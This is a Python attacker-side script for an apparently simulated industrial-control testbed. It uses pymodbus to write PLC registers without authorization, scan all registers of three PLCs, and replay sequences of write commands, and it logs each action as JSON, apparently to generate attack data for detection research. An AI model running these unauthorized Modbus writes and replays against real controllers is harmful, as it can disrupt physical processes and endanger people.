#!/usr/bin/env python3
"""Modbus operations FROM THE ATTACKER CONTAINER.

Unregistered host of the zone (address outside the inventory), on a SIMULATED containerized testbed
(internal zone, no Internet access).
"""
from __future__ import annotations

import argparse
import json
import time
from datetime import datetime, timezone

from pymodbus.client import ModbusTcpClient

PLC_IP = {"plc1": "172.30.20.11", "plc2": "172.30.20.12", "plc3": "172.30.20.13"}
HR_BASE, HR_N = 1024, 13
IR_BASE, IR_N = 100, 10


def trace(**kw) -> dict:
    kw = {"ts": datetime.now(timezone.utc).isoformat(timespec="milliseconds")
          .replace("+00:00", "Z"), "poste": "atk", **kw}
    print(json.dumps(kw, ensure_ascii=False), flush=True)
    return kw


def client(plc: str) -> ModbusTcpClient:
    c = ModbusTcpClient(PLC_IP[plc], port=502, timeout=2)
    if not c.connect():
        trace(action="connexion", cible=plc, resultat="echec")
        raise SystemExit(2)
    return c


def cmd_write(a) -> None:
    c = client(a.plc)
    try:
        old = c.read_holding_registers(a.registre, count=1, device_id=1).registers[0]
        r = c.write_register(a.registre, int(a.valeur), device_id=1)
        ok = not r.isError()
    finally:
        c.close()
    trace(action="ecriture_directe", cible=a.plc, registre=a.registre, old=old,
          nouveau=int(a.valeur), source="hote_non_autorise",
          resultat="ok" if ok else "erreur")
    if not ok:
        raise SystemExit(5)


def cmd_scanner(_a) -> None:
    """Scans all registers of the 3 PLC from a single source."""
    couverture = {}
    total = 0
    for plc in PLC_IP:
        c = client(plc)
        try:
            hr = c.read_holding_registers(HR_BASE, count=HR_N, device_id=1)
            ir = c.read_input_registers(IR_BASE, count=IR_N, device_id=1)
            n = (0 if hr.isError() else HR_N) + (0 if ir.isError() else IR_N)
        finally:
            c.close()
        couverture[plc] = n
        total += n
    trace(action="lecture_systematique", source="hote_non_autorise",
          targets=list(PLC_IP), registers_read=total, couverture=couverture)


def cmd_replay(a) -> None:
    """Replay of a sequence of command messages (FC6 writes) to a PLC from the unauthorized host."""
    valeurs = [int(v) for v in a.valeurs.split(",") if v != ""]
    c = client(a.plc)
    sent = 0
    try:
        for v in valeurs:
            r = c.write_register(a.registre, v, device_id=1)
            if not r.isError():
                sent += 1
            time.sleep(a.periode)
    finally:
        c.close()
    trace(action="rejeu_commande", cible=a.plc, registre=a.registre, valeurs=valeurs,
          sent=sent, source="hote_non_autorise")


def main() -> None:
    ap = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    sub = ap.add_subparsers(dest="cmd", required=True)
    e = sub.add_parser("ecrire")
    e.add_argument("plc", choices=PLC_IP)
    e.add_argument("--registre", type=int, required=True)
    e.add_argument("--valeur", type=int, required=True)
    e.set_defaults(f=cmd_write)
    s = sub.add_parser("scanner")
    s.set_defaults(f=cmd_scanner)
    r = sub.add_parser("rejouer")
    r.add_argument("plc", choices=PLC_IP)
    r.add_argument("--registre", type=int, required=True)
    r.add_argument("--valeurs", required=True, help="séquence de valeurs, séparées par des virgules")
    r.add_argument("--periode", type=float, default=2.0)
    r.set_defaults(f=cmd_replay)
    a = ap.parse_args()
    a.f(a)


if __name__ == "__main__":
    main()
